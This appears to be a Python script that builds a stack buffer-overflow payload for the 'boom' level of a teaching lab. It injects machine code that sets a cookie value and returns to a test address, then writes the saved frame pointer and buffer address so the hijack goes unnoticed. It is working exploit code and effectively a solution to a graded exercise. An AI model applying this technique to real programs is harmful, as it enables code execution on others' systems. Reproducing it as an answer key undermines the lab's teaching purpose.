#!/usr/bin/env python3
"""Build the saved-EBP payload for the boom level."""

from __future__ import annotations

import argparse
import pathlib
import sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / "tools"))

from payload_common import (
    DEFAULT_COOKIE,
    NORMAL_BUFFER,
    NORMAL_CALLER_EBP,
    OFFSET_TO_SAVED_EBP,
    TEST_RETURN,
    little_endian,
    parse_integer,
    push,
    fill_to,
    write_hex,
)


parser = argparse.ArgumentParser()
parser.add_argument("--cookie", type=parse_integer, default=DEFAULT_COOKIE)
parser.add_argument("--buffer-address", type=parse_integer, default=NORMAL_BUFFER)
parser.add_argument("--caller-ebp", type=parse_integer, default=NORMAL_CALLER_EBP)
parser.add_argument("--output", type=pathlib.Path, default=pathlib.Path("build/t05-boom.hex"))
args = parser.parse_args()

code = b"\xb8" + little_endian(args.cookie) + push(TEST_RETURN) + b"\xc3"
payload = fill_to(code, OFFSET_TO_SAVED_EBP)
payload += little_endian(args.caller_ebp)
payload += little_endian(args.buffer_address)
write_hex(args.output, payload)
